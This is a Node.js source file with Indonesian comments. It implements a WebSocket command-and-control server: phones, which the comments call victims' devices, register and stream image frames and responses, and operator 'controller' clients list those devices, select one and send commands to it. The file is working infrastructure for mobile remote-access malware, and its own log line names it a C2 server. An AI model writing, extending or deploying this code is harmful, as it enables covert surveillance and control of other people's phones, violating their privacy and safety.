const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

// Menyimpan daftar HP korban
let agents = new Map(); 
// Menyimpan daftar App Controller yang buka
let controllers = new Set(); 

function broadcastDeviceList() {
    const list = Array.from(agents.entries()).map(([id, data]) => ({
        id, name: data.name, model: data.model
    }));
    const msg = JSON.stringify({ type: 'device_list', devices: list });
    controllers.forEach(c => {
        if (c.readyState === WebSocket.OPEN) c.send(msg);
    });
}

wss.on('connection', (ws, req) => {
    const url = new URL(req.url, 'http://localhost');
    const role = url.searchParams.get('role');

    if (role === 'agent') {
        ws.on('message', (message) => {
            const text = message.toString();
            if (text.startsWith('{')) {
                try {
                    const obj = JSON.parse(text);
                    if (obj.type === 'register') {
                        agents.set(obj.id, { ws, name: obj.name, model: obj.model });
                        broadcastDeviceList();
                        console.log(`Agent connected: ${obj.name} (${obj.id})`);
                    }
                } catch (e) {}
            }
            // Teruskan frame gambar / respon ke Controller
            controllers.forEach(c => {
                if (c.readyState === WebSocket.OPEN) c.send(message);
            });
        });

        ws.on('close', () => {
            for (let [id, data] of agents.entries()) {
                if (data.ws === ws) {
                    agents.delete(id);
                    break;
                }
            }
            broadcastDeviceList();
        });
    } 
    
    else if (role === 'controller') {
        controllers.add(ws);
        broadcastDeviceList(); // Kirim list saat controller baru connect

        ws.on('message', (message) => {
            // Kirim perintah dari Controller ke Agent
            if (ws.targetAgentId && agents.has(ws.targetAgentId)) {
                const agentWs = agents.get(ws.targetAgentId).ws;
                if (agentWs.readyState === WebSocket.OPEN) agentWs.send(message);
            }
        });

        // Controller milih mau kontrol HP yang mana
        ws.on('message', (msg) => {
            try {
                const obj = JSON.parse(msg.toString());
                if (obj.type === 'connect_to') {
                    ws.targetAgentId = obj.id;
                }
            } catch(e) {}
        });

        ws.on('close', () => controllers.delete(ws));
    }
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`C2 Server running on ${PORT}`));